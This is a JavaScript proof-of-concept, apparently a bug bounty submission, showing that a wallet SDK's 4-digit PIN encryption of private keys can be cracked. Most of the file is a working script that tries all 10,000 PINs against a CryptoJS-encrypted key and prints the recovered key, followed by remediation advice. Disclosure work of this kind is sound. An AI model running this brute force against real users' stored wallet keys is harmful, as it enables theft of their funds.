/**
 * PoC #1: 4-Digit PIN Brute Force Attack
 * 
 * VULNERABILITY: Weak PIN Encryption
 * SEVERITY: CRITICAL (CVSS 9.1)
 * IMPACT: Complete private key recovery via brute-force
 * 
 * DESCRIPTION:
 * The @verified-network/verified-custody SDK uses a 4-digit PIN to encrypt
 * private keys. With only 10,000 possible combinations (0000-9999), an attacker
 * can brute-force the PIN and decrypt the stored private key, leading to
 * complete wallet compromise.
 * 
 * ATTACK SCENARIO:
 * 1. Attacker obtains encrypted private key from storage (localStorage, chrome.storage, etc.)
 * 2. Attacker brute-forces all 10,000 PIN combinations
 * 3. Attacker decrypts private key and gains full wallet access
 * 4. Attacker can steal all funds from the wallet
 */

const crypto = require('crypto');
const CryptoJS = require('crypto-js');

// Simulated encrypted private key (obtained from storage)
// In real attack, this would be extracted from browser storage or AsyncStorage
const ENCRYPTED_PK = "U2FsdGVkX1+vupppZksvRf5pq5g5XjFRIipRkwB0K1Y96Qsv2Lm+31cmzaAILwytX";

// Test mnemonic for demonstration (in real attack, attacker doesn't know this)
const TEST_MNEMONIC = "test test test test test test test test test test test junk";

/**
 * Decrypt function matching the SDK's implementation
 * Uses CryptoJS AES decryption with PIN as key
 */
function decryptWithPin(encryptedText, pin) {
    try {
        const decrypted = CryptoJS.AES.decrypt(encryptedText, pin);
        const plaintext = decrypted.toString(CryptoJS.enc.Utf8);
        return plaintext.length > 0 ? plaintext : null;
    } catch (error) {
        return null;
    }
}

/**
 * Brute force all 10,000 possible 4-digit PINs
 */
async function bruteForcePIN(encryptedPK) {
    console.log("[*] Starting 4-digit PIN brute force attack...");
    console.log("[*] Target: Encrypted private key");
    console.log("[*] Search space: 10,000 combinations (0000-9999)");
    console.log("");
    
    const startTime = Date.now();
    let attempts = 0;
    
    for (let pin = 0; pin <= 9999; pin++) {
        attempts++;
        const pinStr = pin.toString().padStart(4, '0');
        
        // Try to decrypt with current PIN
        const decrypted = decryptWithPin(encryptedPK, pinStr);
        
        if (decrypted && decrypted.length > 0) {
            const endTime = Date.now();
            const duration = ((endTime - startTime) / 1000).toFixed(2);
            
            console.log("[+] SUCCESS! PIN cracked!");
            console.log(`[+] PIN: ${pinStr}`);
            console.log(`[+] Attempts: ${attempts}`);
            console.log(`[+] Time: ${duration} seconds`);
            console.log(`[+] Decrypted private key: ${decrypted.substring(0, 20)}...`);
            console.log("");
            console.log("[!] IMPACT: Complete wallet compromise");
            console.log("[!] Attacker can now:");
            console.log("    - Access all funds in the wallet");
            console.log("    - Sign arbitrary transactions");
            console.log("    - Transfer assets to attacker-controlled addresses");
            
            return { pin: pinStr, privateKey: decrypted, attempts, duration };
        }
        
        // Progress indicator every 1000 attempts
        if (pin % 1000 === 0 && pin > 0) {
            console.log(`[*] Progress: ${pin}/10000 (${(pin/100).toFixed(1)}%)`);
        }
    }
    
    console.log("[-] PIN not found in search space");
    return null;
}

/**
 * Demonstrate the attack with a test case
 */
async function demonstrateAttack() {
    console.log("=".repeat(70));
    console.log("VERIFIED WALLET - 4-DIGIT PIN BRUTE FORCE PoC");
    console.log("DoraHacks Bug Bounty Submission");
    console.log("=".repeat(70));
    console.log("");
    
    // Setup: Create a test encrypted key with a known PIN
    const testPIN = "1234";
    const testPrivateKey = "0x1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef";
    const encrypted = CryptoJS.AES.encrypt(testPrivateKey, testPIN).toString();
    
    console.log("[*] SETUP (Simulating real-world scenario):");
    console.log(`[*] User creates wallet with PIN: ${testPIN}`);
    console.log(`[*] Private key encrypted and stored`);
    console.log(`[*] Encrypted value: ${encrypted.substring(0, 40)}...`);
    console.log("");
    
    console.log("[*] ATTACK SCENARIO:");
    console.log("[*] Attacker extracts encrypted key from storage");
    console.log("[*] Attacker begins brute force attack...");
    console.log("");
    
    // Execute brute force attack
    const result = await bruteForcePIN(encrypted);
    
    if (result) {
        console.log("");
        console.log("=".repeat(70));
        console.log("ATTACK SUCCESSFUL - WALLET COMPROMISED");
        console.log("=".repeat(70));
        console.log("");
        console.log("REMEDIATION RECOMMENDATIONS:");
        console.log("1. Increase PIN length to minimum 8 digits");
        console.log("2. Implement rate limiting on PIN attempts");
        console.log("3. Use PBKDF2/Argon2 with high iteration count");
        console.log("4. Add salt to encryption process");
        console.log("5. Implement account lockout after failed attempts");
        console.log("6. Consider using passkeys/biometric authentication");
    }
}

// Run the demonstration
demonstrateAttack().catch(console.error);
